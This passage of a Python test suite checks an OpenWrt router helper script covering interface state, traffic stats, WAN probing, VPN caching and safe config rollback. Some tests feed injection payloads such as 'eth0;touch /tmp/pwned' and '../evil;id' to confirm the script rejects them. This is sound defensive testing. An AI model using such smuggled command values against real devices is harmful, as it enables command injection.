        self.run_helper('iface-state', 'bad router', 'wan', ok=False)
        self.assertEqual(state.read_text(), lan + '\n')
        # A bad row must not replace the file.
        self.run_helper('iface-state', '192.168.1.1', 'wan', stdin='nope\n', ok=False)
        self.assertEqual(state.read_text(), lan + '\n')

    def test_iface_state_empty_stdin_snapshots_that_port_from_uci(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'static',
            'network.wan.ipaddr': '10.0.0.2',
            'firewall.cfg01': 'zone',
            'firewall.cfg01.name': 'wan',
            'firewall.cfg01.network': ['wan'],
        }))
        state = self.root / 'pilot-ifaces'
        wan = self._state_line('wan', 111, 'dhcp', zone='wan')
        lan = self._state_line('lan', 222, 'static', ipaddr='192.168.1.1', zone='lan')
        state.write_text(wan + '\n' + lan + '\n')
        self.run_helper('iface-state', '192.168.1.1', 'wan')
        rows = (state.read_text()).splitlines()
        self.assertIn(lan, rows)
        rewritten = next(line for line in rows if line.startswith('name=wan\t'))
        self.assertIn('proto=static', rewritten)
        self.assertIn('ipaddr=10.0.0.2', rewritten)
        self.assertIn('zone=wan', rewritten)
        self.assertNotIn('password=', rewritten)

    def test_iface_live_is_one_port_and_does_not_call_ifstatus(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'static',
            'network.lan': 'interface',
            'network.lan.proto': 'dhcp',
        }))
        # No ifstatus.json: a live read must not need it.
        res = self.run_helper('iface-live', 'wan')
        self.assertIn('name=wan\t', res.stdout)
        self.assertIn('proto=static', res.stdout)
        self.assertNotIn('\tts=0\t', res.stdout)
        self.assertNotIn('name=lan', res.stdout)
        commands = (self.root / 'commands.jsonl').read_text() if (self.root / 'commands.jsonl').exists() else ''
        self.assertNotIn('ifstatus', commands)
        self.run_helper('iface-live', 'wan', 'lan', ok=False)

    def test_iface_set_skip_reload_still_commits(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.lan': 'interface',
            'network.lan.proto': 'dhcp',
        }))
        self.env['PILOT_SKIP_RELOAD'] = '1'
        res = self.run_helper('iface-set', 'lan', stdin='proto=static\nipaddr=192.168.2.1\nnetmask=255.255.255.0\n')
        self.assertEqual(res.stdout.strip(), 'ok')
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('network.lan.proto'), 'static')
        self.assertEqual(db.get('network.lan.ipaddr'), '192.168.2.1')

    def test_iface_set_failed_reload_is_not_success(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.lan': 'interface',
            'network.lan.proto': 'dhcp',
        }))
        net = self.root / 'services' / 'network'
        net.write_text('#!/bin/sh\nexit 1\n')
        net.chmod(0o755)
        res = self.run_helper('iface-set', 'lan', stdin='proto=static\n', ok=False)
        self.assertNotEqual(res.stdout.strip(), 'ok')
        self.assertIn('network reload failed', res.stderr)
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('network.lan.proto'), 'static')

    def test_iface_list_refreshes_pilot_ifaces_with_current_timestamp(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
            'network.lan': 'interface',
            'network.lan.proto': 'static',
            'network.lan.ipaddr': '192.168.1.1',
            'firewall.cfg01': 'zone',
            'firewall.cfg01.name': 'wan',
            'firewall.cfg01.network': ['wan'],
            'firewall.cfg02': 'zone',
            'firewall.cfg02.name': 'lan',
            'firewall.cfg02.network': ['lan'],
        }))
        state = self.root / 'pilot-ifaces'
        old_wan = self._state_line('wan', 100, 'static', ipaddr='10.0.0.9', zone='wan')
        old_lan = self._state_line('lan', 100, 'static', ipaddr='192.168.1.1', zone='lan')
        state.write_text(old_wan + '\n' + old_lan + '\n')

        res = self.run_helper('iface-list')
        data = json.loads(res.stdout)
        self.assertEqual([item['name'] for item in data], ['wan', 'lan'])

        rows = (state.read_text()).splitlines()
        self.assertEqual(len(rows), 2)
        wan_row = next(line for line in rows if line.startswith('name=wan\t'))
        self.assertIn('proto=dhcp', wan_row)
        self.assertNotIn('\tts=100\t', wan_row)
        self.assertNotIn('\tts=0\t', wan_row)
        lan_row = next(line for line in rows if line.startswith('name=lan\t'))
        self.assertIn('ipaddr=192.168.1.1', lan_row)
        self.assertNotIn('\tts=100\t', lan_row)
        self.assertNotIn('\tts=0\t', lan_row)

    def test_iface_list_uses_batched_uci_show_without_fork_storm(self):
        uci_config = {
            'network.loopback': 'interface', 'network.loopback.proto': 'static', 'network.loopback.device': 'lo',
            'network.lan': 'interface', 'network.lan.proto': 'static', 'network.lan.ipaddr': '192.168.1.1', 'network.lan.device': 'br-lan',
            'network.wan': 'interface', 'network.wan.proto': 'dhcp', 'network.wan.device': 'eth0',
            'network.guest': 'interface', 'network.guest.proto': 'static', 'network.guest.ipaddr': '192.168.2.1',
            'network.awg0': 'interface', 'network.awg0.proto': 'amneziawg',
            'network.wg1': 'interface', 'network.wg1.proto': 'wireguard',
            'firewall.@zone[0].name': 'lan', 'firewall.@zone[0].network': ['lan'],
            'firewall.@zone[1].name': 'wan', 'firewall.@zone[1].network': ['wan'],
        }
        (self.root / 'uci.json').write_text(json.dumps(uci_config))
        (self.root / 'sys-net' / 'awg0').mkdir(parents=True, exist_ok=True)
        (self.root / 'commands.jsonl').unlink(missing_ok=True)

        res = self.run_helper('iface-list')
        data = json.loads(res.stdout)
        names = [item['name'] for item in data]
        self.assertEqual(names, ['loopback', 'lan', 'wan', 'guest', 'awg0', 'wg1'])
        by_name = {item['name']: item for item in data}
        self.assertTrue(by_name['awg0']['isVPN'])
        self.assertTrue(by_name['wg1']['isVPN'])
        self.assertEqual(by_name['lan']['zone'], 'lan')
        self.assertEqual(by_name['wan']['zone'], 'wan')

        uci_calls = self.logged_commands('uci')
        self.assertLessEqual(len(uci_calls), 5, f'Expected batched uci show calls, got {len(uci_calls)}: {uci_calls}')

    def test_client_rates_preserves_64bit_counters_and_sums_roaming_aps(self):
        (self.root / 'sys-net' / 'phy0-ap0').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'phy1-ap0').mkdir(parents=True, exist_ok=True)
        sta_file = self.root / 'iw_station_dump.txt'
        # Each AP mock emits 2,000,000,000 rx / 1,500,000,000 tx -> summed = 4,000,000,000 / 3,000,000,000 (> INT32_MAX)
        sta_file.write_text("Station aa:bb:cc:dd:ee:ff (on ap)\n\trx bytes: 2000000000\n\ttx bytes: 1500000000\n")

        self.env['TEST_NOW'] = '2026-10-23T12:00:00+00:00'
        out = self.run_helper('client-rates').stdout
        data = json.loads(out)
        wifi = next(r for r in data['rates'] if r['mac'] == 'aa:bb:cc:dd:ee:ff')
        self.assertEqual(wifi['rx_bytes'], 3000000000)
        self.assertEqual(wifi['tx_bytes'], 4000000000)

    def test_stats_uses_probe_wan_dev_fallback_and_large_wifi_counters(self):
        (self.root / 'sys-net' / 'awg0' / 'statistics').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'awg0' / 'statistics' / 'rx_bytes').write_text('1000\n')
        (self.root / 'sys-net' / 'awg0' / 'statistics' / 'tx_bytes').write_text('2000\n')
        (self.root / 'sys-net' / 'pppoe-wan' / 'statistics').mkdir(parents=True, exist_ok=True)
        (self.root / 'sys-net' / 'pppoe-wan' / 'statistics' / 'rx_bytes').write_text('5000\n')
        (self.root / 'sys-net' / 'pppoe-wan' / 'statistics' / 'tx_bytes').write_text('6000\n')
        (self.root / 'sys-net' / 'phy0-ap0').mkdir(parents=True, exist_ok=True)
        (self.root / 'uci.json').write_text(json.dumps({'network.awg0': 'interface', 'network.awg0.proto': 'amneziawg'}))
        (self.root / 'pilot-probe').write_text('wan_dev=pppoe-wan\nwan_state=ok\n')
        (self.root / 'ip_route.txt').write_text('default dev awg0\n')
        (self.root / 'iw_station_dump.txt').write_text("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 3500000000\n\ttx bytes: 4200000000\n")

        out = self.run_helper('stats').stdout
        self.assertIn('wan_dev=pppoe-wan\n', out)
        self.assertIn('if_pppoe-wan_rx=5000\n', out)
        self.assertIn('dev_counter=aa:bb:cc:dd:ee:ff|4200000000|3500000000|W\n', out)

    def test_wan_probe_tolerates_one_lost_ping(self):
        self.write_wan_ifstatus(
            up=True,
            l3_device='eth1',
            address='100.64.0.10',
            nexthop='100.64.0.1',
            dns=['195.208.4.1']
        )
        self.env['PING_OK'] = '100.64.0.1 195.208.4.1'
        self.env['PING_FAIL_ONCE'] = '100.64.0.1 195.208.4.1'
        self.run_helper('probe')
        text = (self.root / 'pilot-probe').read_text()
        self.assertIn('wan_state=ok\n', text)
        self.assertIn('probe_gw=1\n', text)
        self.assertIn('probe_ru=1\n', text)
        gw = [args for args in self.logged_commands('ping') if args[-1] == '100.64.0.1']
        ext = [args for args in self.logged_commands('ping') if args[-1] == '195.208.4.1']
        self.assertEqual(len(gw), 2)
        self.assertEqual(len(ext), 2)
        self.assertTrue(all(a[a.index('-c') + 1] == '1' for a in gw + ext))

    def test_vpn_cache_tracks_luci_changes_and_revalidates_names(self):
        (self.root / 'sys-net' / 'awg0' / 'statistics').mkdir(parents=True)
        (self.root / 'sys-net' / 'awg0' / 'statistics' / 'rx_bytes').write_text('10\n')
        (self.root / 'sys-net' / 'awg0' / 'statistics' / 'tx_bytes').write_text('11\n')
        (self.root / 'uci.json').write_text(json.dumps({
            'network.awg0': 'interface',
            'network.awg0.proto': 'amneziawg',
        }))
        (self.root / 'ip_route.txt').write_text('default via 192.0.2.1 dev wan\n')
        first = self.run_helper('stats').stdout
        self.assertIn('if_awg0_rx=10\n', first)
        cache = self.root / 'pilot-tuns.cache'
        self.assertTrue(cache.exists())
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        second = self.run_helper('stats').stdout
        self.assertIn('if_awg0_rx=10\n', second)
        self.assertEqual(self.logged_commands('uci'), [], 'unchanged vpn set must reuse the cache')

        (self.root / 'sys-net' / 'awg1' / 'statistics').mkdir(parents=True)
        (self.root / 'sys-net' / 'awg1' / 'statistics' / 'rx_bytes').write_text('20\n')
        (self.root / 'sys-net' / 'awg1' / 'statistics' / 'tx_bytes').write_text('21\n')
        db = json.loads((self.root / 'uci.json').read_text())
        db['network.awg1'] = 'interface'
        db['network.awg1.proto'] = 'wireguard'
        (self.root / 'uci.json').write_text(json.dumps(db))
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        added = self.run_helper('stats').stdout
        self.assertIn('if_awg1_rx=20\n', added)
        self.assertTrue(self.logged_commands('uci'), 'a new vpn must bypass the cache on the next poll')
        cached_names = cache.read_text().strip().split('|')[-1].split()
        self.assertIn('awg0', cached_names)
        self.assertIn('awg1', cached_names)

        shutil.rmtree(self.root / 'sys-net' / 'awg1')
        db.pop('network.awg1', None)
        db.pop('network.awg1.proto', None)
        (self.root / 'uci.json').write_text(json.dumps(db))
        removed = self.run_helper('stats').stdout
        self.assertNotIn('if_awg1_rx=', removed)
        cached_names = cache.read_text().strip().split('|')[-1].split()
        self.assertNotIn('awg1', cached_names)
        self.assertIn('awg0', cached_names)

        poisoned = self.root / 'sys-net' / 'ab!'
        (poisoned / 'statistics').mkdir(parents=True)
        (poisoned / 'statistics' / 'rx_bytes').write_text('99\n')
        (poisoned / 'statistics' / 'tx_bytes').write_text('99\n')
        parts = cache.read_text().strip().split('|')
        self.assertEqual(len(parts), 3)
        parts[2] = (parts[2] + ' ab!').strip()
        cache.write_text('|'.join(parts) + '\n')
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        guarded = self.run_helper('stats').stdout
        self.assertNotIn('if_ab!', guarded)
        self.assertNotIn('ab!', cache.read_text().split('|')[-1])
        self.assertEqual(self.logged_commands('uci'), [], 'revalidating a cached name must not force a UCI scan')

    def test_stats_rejects_invalid_probe_wan_dev(self):
        (self.root / 'sys-net' / 'awg0').mkdir(parents=True)
        (self.root / 'uci.json').write_text(json.dumps({
            'network.awg0': 'interface',
            'network.awg0.proto': 'amneziawg',
        }))
        (self.root / 'ip_route.txt').write_text('default dev awg0\n')
        (self.root / 'pilot-probe').write_text('wan_dev=eth0;touch /tmp/pwned\nwan_state=ok\n')
        out = self.run_helper('stats').stdout
        self.assertIn('wan_dev=wan\n', out)
        self.assertNotIn('eth0;touch', out)
        self.assertNotIn('pwned', out)

    def test_ensure_probe_cron_does_not_touch_flash_when_already_installed(self):
        cron = self.root / 'cron'
        cron.write_text('* * * * * PILOT_CLIENT=cron sh /etc/vpnsplit/pilot.sh probe # pilot-probe\n')
        old_mtime = 1_700_000_000
        os.utime(cron, (old_mtime, old_mtime))
        self.env['PIDOF_ALIVE'] = 'crond'
        self.run_helper('health')
        self.assertEqual(int(cron.stat().st_mtime), old_mtime, 'health must not touch crontab when probe lines already exist')

    def test_probe_does_not_failover_to_direct_when_vpn_targets_are_unknown(self):
        (self.root / 'sys-net' / 'awg0').mkdir(parents=True)
        (self.root / 'uci.json').write_text(json.dumps({
            'network.awg0': 'interface',
            'network.awg0.proto': 'amneziawg',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
        }))
        (self.root / 'active').write_text('awg0\n')
        (self.root / 'vpnsplit').mkdir(exist_ok=True)
        (self.root / 'vpnsplit' / 'dns.conf').write_text('')
        self.env['TEST_IFSTATUS'] = json.dumps({
            'up': True, 'l3_device': 'eth0',
            'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '10.0.0.1'}],
            'ipv4-address': [{'address': '10.0.0.2', 'mask': 24}],
            'dns-server': ['10.0.0.53'],
        })
        self.env['PING_OK'] = '10.0.0.1 10.0.0.53'
        res = self.run_helper('probe')
        self.assertIn('probe_awg0=unknown\n', res.stdout)
        self.assertEqual((self.root / 'active').read_text().strip(), 'awg0', 'unknown vpn targets must not trigger failover to direct')

    def test_probe_wan_skips_zero_gateway_on_pppoe(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': 'wan',
        }))
        self.env['TEST_IFSTATUS'] = json.dumps({
            'up': True, 'l3_device': 'pppoe-wan',
            'route': [{'target': '0.0.0.0', 'mask': 0, 'nexthop': '0.0.0.0'}],
            'ipv4-address': [{'address': '198.51.100.2', 'mask': 32}],
            'dns-server': ['198.51.100.53'],
        })
        self.env['PING_OK'] = '198.51.100.53'
        res = self.run_helper('probe')
        self.assertIn('wan_state=ok\n', res.stdout)
        pings = self.logged_commands('ping')
        self.assertFalse(any('0.0.0.0' in args for args in pings), f'must not ping 0.0.0.0 gateway: {pings}')

    def test_iface_set_preserves_glob_characters_in_pppoe_password(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'pppoe',
        }))
        self.env['PILOT_SKIP_RELOAD'] = '1'
        self.run_helper(
            'iface-set', 'wan',
            stdin='proto=pppoe\nusername=user1\npassword=p*a?s[1]s\n',
        )
        db = json.loads((self.root / 'uci.json').read_text())
        self.assertEqual(db.get('network.wan.password'), 'p*a?s[1]s')

    def test_update_zapret_rejects_invalid_version(self):
        res = self.run_helper('update-zapret', '../evil;id', ok=False)
        self.assertIn('invalid_version=1', res.stderr)

    def test_safe_arm_validation_and_confirm(self):
        res_sec = self.run_helper('safe-arm', '5', 'network', ok=False)
        self.assertIn('seconds must be 20..600', res_sec.stderr)

        res_cfg = self.run_helper('safe-arm', '30', 'unsupported_config', ok=False)
        self.assertIn('cannot be guarded', res_cfg.stderr)

        (self.root / 'config' / 'network').write_text('config interface "lan"\n')
        res_arm = self.run_helper('safe-arm', '45', 'network', stdin='Test safe change\n')
        self.assertIn('remaining=45', res_arm.stdout)
        safe_dir = self.root / 'pilot-safe'
        self.assertTrue(safe_dir.exists())
        self.assertTrue((safe_dir / 'network.cfg').exists())

        res_confirm = self.run_helper('safe-confirm')
        self.assertIn('ok', res_confirm.stdout)
        self.assertFalse(safe_dir.exists())

        res_confirm2 = self.run_helper('safe-confirm')
        self.assertIn('nothing pending', res_confirm2.stdout)

    def test_safe_rollback_restores_config(self):
        cfg_file = self.root / 'config' / 'wireless'
        cfg_file.write_text('original wireless config\n')
        self.run_helper('safe-arm', '60', 'wireless', stdin='Updating wifi\n')

        cfg_file.write_text('broken wireless config\n')

        self.run_helper('safe-rollback')
        self.assertEqual(cfg_file.read_text(), 'original wireless config\n')

    def test_safe_arm_with_legacy_epoch_timer_does_not_rollback(self):
        cfg_file = self.root / 'config' / 'wireless'
        cfg_file.write_text('original wireless config\n')
        safe_dir = self.root / 'pilot-safe'
        safe_dir.mkdir()
        (safe_dir / 'wireless.cfg').write_text('original wireless config\n')

        now_res = subprocess.run(['date', '+%s'], capture_output=True, text=True, env=self.env, check=True)
        epoch_deadline = int(now_res.stdout.strip()) + 60
        (safe_dir / 'deadline').write_text(f'{epoch_deadline}\n')

        res_legacy = self.run_helper('safe-status')
        self.assertIn('armed=1\n', res_legacy.stdout)
        self.assertIn('remaining=60\n', res_legacy.stdout)

        cfg_file.write_text('updated wireless config\n')
        legacy_timer_script = f'''
echo $$ > "{safe_dir / 'timer'}"
while [ "$(cat "{safe_dir / 'timer'}" 2>/dev/null)" = "$$" ]; do
    d=$(cat "{safe_dir / 'deadline'}" 2>/dev/null)
    if [ -n "$d" ] && [ "$(date +%s)" -ge "$d" ]; then
        /bin/sh "{self.helper}" safe-rollback timer >/dev/null 2>&1
        exit 0
    fi
    sleep 0.1
done
'''
        timer_proc = subprocess.Popen(['/bin/sh', '-c', legacy_timer_script], env=self.env)
        try:
            deadline_wait = time.monotonic() + 3.0
            while not (safe_dir / 'timer').exists() and time.monotonic() < deadline_wait:
                time.sleep(0.05)
            self.assertEqual((safe_dir / 'timer').read_text().strip(), str(timer_proc.pid))

            (self.root / 'commands.jsonl').unlink(missing_ok=True)
            res_arm = self.run_helper('safe-arm', '90', 'wireless', stdin='Migrated safe change\n')
            self.assertIn('remaining=90\n', res_arm.stdout)

            # The legacy epoch timer must exit cleanly without rolling back the new arm.
            self.assertEqual(timer_proc.wait(timeout=3), 0)
            self.assertFalse((safe_dir / 'deadline').exists())
            self.assertEqual((safe_dir / 'deadline_mono').read_text().strip(), '1090')
            self.assertEqual(cfg_file.read_text(), 'updated wireless config\n')
            self.assertEqual(self.logged_commands('uci'), [])

            res_status = self.run_helper('safe-status')
            self.assertIn('armed=1\n', res_status.stdout)
            self.assertIn('remaining=90\n', res_status.stdout)
        finally:
            if timer_proc.poll() is None:
                timer_proc.kill()
                timer_proc.wait(timeout=2)

    def test_safe_rollback_reverts_uci_even_when_config_file_unchanged(self):
        (self.root / 'config' / 'wireless').write_text('config wifi-device "radio0"\n')
        (self.root / 'config' / 'network').write_text('config interface "lan"\n')
        self.run_helper('safe-arm', '60', 'wireless', 'network', stdin='Staged UCI edit\n')

        # Simulate SSH drop between `uci set` and `uci commit`: disk files match snapshots.
        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        res = self.run_helper('safe-rollback')
        self.assertEqual(res.stdout.strip(), 'rolled_back=')

        uci_calls = self.logged_commands('uci')
        self.assertIn(['-q', 'revert', 'wireless'], uci_calls)
        self.assertIn(['-q', 'revert', 'network'], uci_calls)

    def test_safe_rollback_restores_forget_device_side_files(self):
        dhcp_cfg = self.root / 'config' / 'dhcp'
        dhcp_cfg.write_text('config host\n\toption mac "aa:bb:cc:dd:ee:ff"\n')
        (self.root / 'uci.json').write_text(json.dumps({
            'dhcp.host0': 'host',
            'dhcp.host0.mac': 'aa:bb:cc:dd:ee:ff',
            'dhcp.host0.name': 'phone',
        }))
        names_file = self.router / 'device-names'
        names_file.write_text('aa:bb:cc:dd:ee:ff\tMyPhone\n')
        mdns_file = self.root / 'pilot-mdns'
        mdns_file.write_text('aa:bb:cc:dd:ee:ff\t192.0.2.50\tmyphone.local\n')
        leases_file = self.root / 'dhcp.leases'
        leases_file.write_text('1700000000 aa:bb:cc:dd:ee:ff 192.0.2.50 phone *\n')
        self.env['PILOT_DHCP_LEASES'] = str(leases_file)
        bypass = self.bypass_file()
        bypass.write_text('BYPASS_IPS="192.0.2.50 "\n')

        self.run_helper('safe-arm', '60', 'dhcp', stdin='Forget phone\n')
        # Simulate deletion of /etc/config/dhcp host entry + side-file cleanup.
        dhcp_cfg.write_text('# host removed\n')
        self.run_helper('forget-device', 'aa:bb:cc:dd:ee:ff', '192.0.2.50')

        self.assertNotIn('MyPhone', names_file.read_text())
        self.assertNotIn('myphone.local', mdns_file.read_text())
        self.assertEqual(leases_file.read_text(), '')
        self.assertEqual(bypass.read_text().strip(), 'BYPASS_IPS=""')

        (self.root / 'commands.jsonl').unlink(missing_ok=True)
        (self.root / 'ip-rules').unlink(missing_ok=True)
        self.run_helper('safe-rollback')

        self.assertEqual(dhcp_cfg.read_text(), 'config host\n\toption mac "aa:bb:cc:dd:ee:ff"\n')
        self.assertEqual(names_file.read_text(), 'aa:bb:cc:dd:ee:ff\tMyPhone\n')
        self.assertEqual(mdns_file.read_text(), 'aa:bb:cc:dd:ee:ff\t192.0.2.50\tmyphone.local\n')
        self.assertEqual(leases_file.read_text(), '1700000000 aa:bb:cc:dd:ee:ff 192.0.2.50 phone *\n')
        self.assertEqual(bypass.read_text(), 'BYPASS_IPS="192.0.2.50 "\n')
        self.assertIn('rule add from 192.0.2.50/32 table 200', (self.root / 'ip-rules').read_text())

    def test_wan_if_name_and_vpn_dns_do_not_expand_globs_in_uci(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'network.wan': 'interface',
            'network.wan.proto': 'pppoe',
            'network.wan.password': '*',
            'network.wan.ipaddr': '192.0.2.50',
            'network.wan.dns': '198.51.100.2',
            'network.awg0': 'interface',
            'network.awg0.proto': 'amneziawg',
            'network.awg0.dns': '198.51.100.53',
        }))
        decoy_dir = self.root / 'glob_cwd'
        decoy_dir.mkdir()
        (decoy_dir / 'decoy_a').write_text('x')
        (decoy_dir / 'network.wan.password=decoy').write_text('x')
        (decoy_dir / '192.0.2.50').write_text('x')

        helper_text = self.helper.read_text()
        prelude = helper_text.split('\ncase "$CMD" in\n', 1)[0]
        probe_script = f'''{prelude}
cd "{decoy_dir}"
set -f
w=$(wan_if_name)
wan_if_name >/dev/null
vpn_dns_candidates awg0 >/dev/null
case "$-" in *f*) echo "noglob_preserved=1" ;; *) echo "noglob_preserved=0" ;; esac
echo "wan=$w"
set +f
cands=$(vpn_dns_candidates awg0)
vpn_dns_candidates awg0 >/dev/null
case "$-" in *f*) echo "glob_restored=0" ;; *) echo "glob_restored=1" ;; esac
echo "cands=$cands"
'''
        probe_path = self.root / 'probe_wan_glob.sh'
        probe_path.write_text(probe_script)
        res = subprocess.run(['/bin/sh', str(probe_path), 'helper', 'status'], capture_output=True, text=True, env=self.env, timeout=10, check=True)
        self.assertIn('wan=wan\n', res.stdout)
        self.assertIn('noglob_preserved=1\n', res.stdout)
        self.assertIn('glob_restored=1\n', res.stdout)
        self.assertIn('cands=198.51.100.53\n', res.stdout)

    def test_wan_if_name_firewall_zone_does_not_expand_globs(self):
        (self.root / 'uci.json').write_text(json.dumps({
            'firewall.@zone[0]': 'zone',
            'firewall.@zone[0].name': 'wan',
            'firewall.@zone[0].network': '*',
            'network.wan': 'interface',
            'network.wan.proto': 'dhcp',
        }))
        decoy_dir = self.root / 'glob_zone_cwd'
        decoy_dir.mkdir()
        (decoy_dir / 'eth9').write_text('x')

        helper_text = self.helper.read_text()
        prelude = helper_text.split('\ncase "$CMD" in\n', 1)[0]
        probe_script = f'''{prelude}
cd "{decoy_dir}"
set +f
w=$(wan_if_name)
case "$-" in *f*) echo "glob_restored=0" ;; *) echo "glob_restored=1" ;; esac
echo "wan=$w"
'''
        probe_path = self.root / 'probe_fw_glob.sh'
        probe_path.write_text(probe_script)
        res = subprocess.run(['/bin/sh', str(probe_path), 'helper', 'status'], capture_output=True, text=True, env=self.env, timeout=10, check=True)
        self.assertIn('wan=wan\n', res.stdout)
        self.assertIn('glob_restored=1\n', res.stdout)

    def test_safe_arm_and_backups_enforce_0700_and_0600_permissions(self):
        cfg_file = self.root / 'config' / 'wireless'
        cfg_file.write_text('config wifi-device "radio0"\n')
        (self.root / 'uci.json').write_text(json.dumps({
            'wireless.radio0': 'wifi-device',
            'wireless.default_radio0': 'wifi-iface',
        }))

        self.run_helper('safe-arm', '60', 'wireless', stdin='Safe perms test\n')
        safe_dir = self.root / 'pilot-safe'
        self.assertEqual(safe_dir.stat().st_mode & 0o777, 0o700)
        self.assertEqual((safe_dir / 'wireless.cfg').stat().st_mode & 0o777, 0o600)
        self.assertEqual((safe_dir / 'titles').stat().st_mode & 0o777, 0o600)

        self.run_helper('set-wifi', '0', stdin='ssid=Net\n')
        backups_dir = self.root / 'backups'
        self.assertEqual(backups_dir.stat().st_mode & 0o777, 0o700)
        uci_backups = list(backups_dir.glob('wireless-*.uci'))
        self.assertTrue(uci_backups)
        for bak in uci_backups:
            self.assertEqual(bak.stat().st_mode & 0o777, 0o600)

    def test_safe_rollback_with_stale_timer_token_does_not_revert_new_round(self):
        cfg_file = self.root / 'config' / 'network'
        cfg_file.write_text('round1-original\n')
        self.run_helper('safe-arm', '60', 'network', stdin='Round 1\n')
        safe_dir = self.root / 'pilot-safe'
        stale_token = (safe_dir / 'token').read_text().strip()
        self.assertTrue(stale_token)
        self.run_helper('safe-confirm')

        cfg_file.write_text('round2-updated\n')
        self.run_helper('safe-arm', '60', 'network', stdin='Round 2\n')
        new_token = (safe_dir / 'token').read_text().strip()
        # Even if round 2 was armed in the same second, keep distinct tokens or verify mismatch guard:
        if new_token == stale_token:
            (safe_dir / 'token').write_text(stale_token + '-round2\n')

        res_stale = self.run_helper('safe-rollback', 'timer', stale_token)
        self.assertIn('nothing pending', res_stale.stdout)
        self.assertTrue(safe_dir.exists())
        self.assertEqual(cfg_file.read_text(), 'round2-updated\n')

        res_legacy_timer = self.run_helper('safe-rollback', 'timer')
        self.assertIn('nothing pending', res_legacy_timer.stdout)
        self.assertTrue(safe_dir.exists())

    def test_domains_and_set_domains_roundtrip(self):
        (self.router / 'dns.conf').write_text('RU_DNS="192.168.1.1"\nGLOBAL_DNS="10.2.0.1"\n')
        res_set = self.run_helper(
            'set-domains',
            stdin='direct=yandex.ru\ndirect=vk.com\nvpn=netflix.com\n'
        )
        self.assertIn('ok', res_set.stdout)

        res_get = self.run_helper('domains')
        self.assertIn('direct:yandex.ru', res_get.stdout)
        self.assertIn('direct:vk.com', res_get.stdout)
        self.assertIn('vpn:netflix.com', res_get.stdout)

    def test_domains_reports_prefix_files_without_a_fixed_name(self):
        (self.router / 'ru.zone').write_text('2.56.24.0/22\n2.57.0.0/24\n\n')
        (self.router / 'blocks.zone').write_text('203.0.113.0/24\n')
        (self.router / 'readme.txt').write_text('not a prefix list\n')
        out = self.run_helper('domains').stdout.splitlines()
        self.assertIn('zone_file:ru.zone|direct|2|0', out)
        self.assertIn('zone_file:blocks.zone|direct|1|0', out)
        self.assertFalse(any('readme.txt' in line for line in out))
        self.assertFalse(any(line.startswith('direct:2.') or line.startswith('direct:203.') for line in out))

    def test_zone_put_and_delete_roundtrip_any_name(self):
        created = self.run_helper(
            'zone-put', 'blocks.zone', 'direct',
            stdin='203.0.113.0/24\n198.51.100.0/25\n#pilot-end 2\n'
        )
        self.assertIn('ok ', created.stdout)
        stored = self.router / 'prefix-files' / 'blocks.zone'
        self.assertTrue(stored.is_file())
        self.assertEqual(stored.read_text().splitlines(), ['203.0.113.0/24', '198.51.100.0/25'])
        meta = (self.router / 'prefix-files' / 'blocks.zone.meta').read_text()
        self.assertIn('target=direct', meta)
        self.assertNotIn('ru4', meta)
        lines = self.run_helper('zone-lines', 'blocks.zone').stdout.splitlines()
        self.assertEqual(lines, ['203.0.113.0/24', '198.51.100.0/25'])
        listed = self.run_helper('domains').stdout
        self.assertIn('zone_file:blocks.zone|direct|2|0', listed)
        removed = self.run_helper('zone-del', 'blocks.zone')
        self.assertIn('ok ', removed.stdout)
        self.assertFalse(stored.exists())
        self.assertNotIn('blocks.zone', self.run_helper('domains').stdout)

    def test_prefix_rules_return_after_firewall_reload(self):
        self.env['PILOT_PREFIX_NFT'] = '1'
        created = self.run_helper(
            'zone-put', 'telegram', 'vpn',
            stdin='203.0.113.0/24\n#pilot-end 1\n',
        )
        self.assertIn('ok ', created.stdout)
        named = self.run_helper(
            'name-put', 'telegram', 'vpn',
            stdin='telegram.org\n#pilot-end 1\n',
        )
        self.assertIn('ok ', named.stdout)
        direct = self.run_helper(
            'zone-put', 'directs', 'direct',
            stdin='203.0.113.0/24\n#pilot-end 1\n',
        )
        self.assertIn('ok ', direct.stdout)

        def rules():
            state = json.loads((self.root / 'nft_prefix_state.json').read_text())
            return state['chains']['pilot_prefix']['rules']

        self.assertEqual(len(rules()), 2)
        listed = self.run_helper('domains').stdout
        self.assertIn('zone_file:telegram|vpn|1|1', listed)
        self.assertIn('zone_file:directs|direct|1|1', listed)
        self.assertIn('name_file:telegram|vpn|1|1', listed)

        state_path = self.root / 'nft_prefix_state.json'
        state = json.loads(state_path.read_text())
        kept_sets = state['sets']
        state['chains'].pop('pilot_prefix', None)
        state_path.write_text(json.dumps(state))

        wiped = self.run_helper('domains').stdout
        self.assertIn('zone_file:telegram|vpn|1|0', wiped)
        self.assertIn('zone_file:directs|direct|1|0', wiped)
        self.assertIn('name_file:telegram|vpn|1|1', wiped)
        self.assertEqual(json.loads(state_path.read_text())['sets'].keys(), kept_sets.keys())

        self.run_helper('probe')
        restored = self.run_helper('domains').stdout
        self.assertIn('zone_file:telegram|vpn|1|1', restored)
        self.assertIn('zone_file:directs|direct|1|1', restored)
        self.assertIn('name_file:telegram|vpn|1|1', restored)
        once = rules()
        self.assertEqual(len(once), 2)
        handles = sorted(rule['handle'] for rule in once)
